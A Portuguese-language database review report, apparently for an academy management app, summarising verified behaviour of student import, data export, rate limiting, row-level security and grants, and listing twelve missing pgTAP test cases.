- **Duplicados:** `JOSÉ DA SILVA` e `  jose da   silva ` contra `José  da Silva` gravado → `duplicate`;
  arquivado conta; mesmo nome com outro nascimento → `create`; `D'Avila`/`D’Ávila` (apóstrofo curvo)
  → `duplicate` (o `unaccent` normaliza); NBSP no meio do nome também colapsa.
- **Regra do menor:** nascido há 18 anos menos 1 dia → `create_inactive_minor`; há 18 anos exatos →
  adulto; menor `experimental` sem responsável → inativo; parentesco sozinho → `import_guardian_invalid`.
- **Irmãos:** mesmo responsável (nome sem acento/maiúscula, telefone com ou sem máscara) → uma ficha só
  dentro do arquivo.
- **Contador de matrícula:** travado na gravação; erros e duplicados não gastam número; o contador
  termina no último número + 1; `create_student` concorrente espera a trava (sem ciclo de travas: a
  importação trava limite → contador; as outras funções travam só um dos dois).
- **Desempenho no pior caso:** 1.000 menores, cada um com responsável (aluno, evento, responsável,
  vínculo e as auditorias), numa academia com 5.000 alunos: prévia 0,34 s, gravação 1,2 s.
- **`export_academy_data`:** só o dono (admin, dono da B, plataforma, `null` → `forbidden`); a suspensa
  exporta; todas as FKs das tabelas exportadas são compostas com `academy_id` (conferido no catálogo:
  `classes`, `class_schedules`, `attendance`, `graduations`, `belt_levels`, `student_ranks`,
  `invoices`, `payments`, `certificates`, `leads`), e cada junção da função ainda filtra a academia:
  isolamento em duas camadas. Nenhuma coluna proibida (li as 11 subconsultas). Limite 3/h e registro
  conferidos pelos testes `43` (G1 a G5).
- **`consume_rate_limit`:** sem execute para `authenticated`/`anon`; upsert atômico (a segunda sessão
  espera a primeira e conta certo); chaves por academia ou pessoa, baldes separados pelo CHECK; o
  consumo vem depois do papel e do guarda em todas as seis funções; a limpeza apaga só janelas velhas
  da mesma chave (a tabela fica limitada a chaves x baldes).
- **Catálogo:** as 19 funções novas ou recriadas têm `search_path=""`; as oito de `private` não têm
  execute para a API; as oito públicas só para `authenticated`. As quatro tabelas novas e
  `action_rate_limits` têm RLS; `authenticated` só tem `SELECT` em `student_imports`, `data_exports` e
  `onboarding_dismissals`; `support_messages` sem nenhum grant (o dono da A recebe `permission denied`
  ao ler direto); `service_role` só `REFERENCES`/`TRIGGER`.
- **RLS direta:** o dono da B lê 0 linhas de `student_imports`, `data_exports` e
  `onboarding_dismissals` da A; o admin da A não lê `data_exports` nem a dispensa do dono.
- **Primeiros passos e mensagens:** dono da B, professor da A → `forbidden` em `academy_onboarding`,
  `dismiss_onboarding` e `send_support_message` na A; `platform_support_messages` e
  `set_support_message_status` → `forbidden` para o dono; a plataforma sem vínculo não manda mensagem
  pela academia; o admin não vê a mensagem do dono em `my_support_messages`; na suspensa o dono
  exporta e manda mensagem, mas convidar dá `academy_suspended`.
- **Convites recriados:** `diff` contra `20261230000200_academy_write_guard.sql` e
  `20261226000300_portal_review_fixes.sql`: só a linha do consumo (e `create or replace` no lugar de
  `drop/create`). No banco, só `create_invitation`, `create_portal_invitation` e `create_academy`
  (plataforma) criam token de convite: não há caminho que fuja do limite.

### Lacunas nos testes pgTAP

- **T1:** prévia = gravação com tab, NBSP e U+001C nas pontas do nome do aluno e do responsável (BD-M1).
- **T2:** ordem de trava da gravação (o contador ou o advisory lock antes de `v_seen`), presa no
  `prosrc` (BD-B1).
- **T3:** linhas que não são objeto (`"texto"`, `null`, array aninhado) e campos não texto (objeto,
  array, número no nome) (BD-B4).
- **T4:** responsável legal com parentesco `other`/`grandparent` (o comportamento escolhido, BD-B5); hoje
  só `mother`.
- **T5:** responsável já cadastrado na academia com o mesmo telefone (BD-B6).
- **T6:** fronteira dos 18 anos (18 anos menos 1 dia = menor; 18 exatos = adulto).
- **T7:** vínculo `removed` ou `suspended` (não a academia) recusado em `import_students`,
  `export_academy_data`, `send_support_message` e `dismiss_onboarding`.
- **T8:** recusas de papel na importação não consomem tentativa (o `43` confere isso na exportação, D7;
  o `42` só confere a suspensa, F3).
- **T9:** gravação que falha no fim não conta no limite: o teste deve prender o comportamento escolhido
  (hoje não conta; SEG-B4(b)).
- **T10:** tamanho máximo do corpo e dos campos (`import_too_large`, se BD-B3 for corrigido).
- **T11:** `page_path` com `//` e corpo só de quebras de linha (BD-B7).
- **T12:** desempenho da exportação perto do `statement_timeout` (o script `data_export.mjs` com
  ~300 mil presenças) (BD-B2).
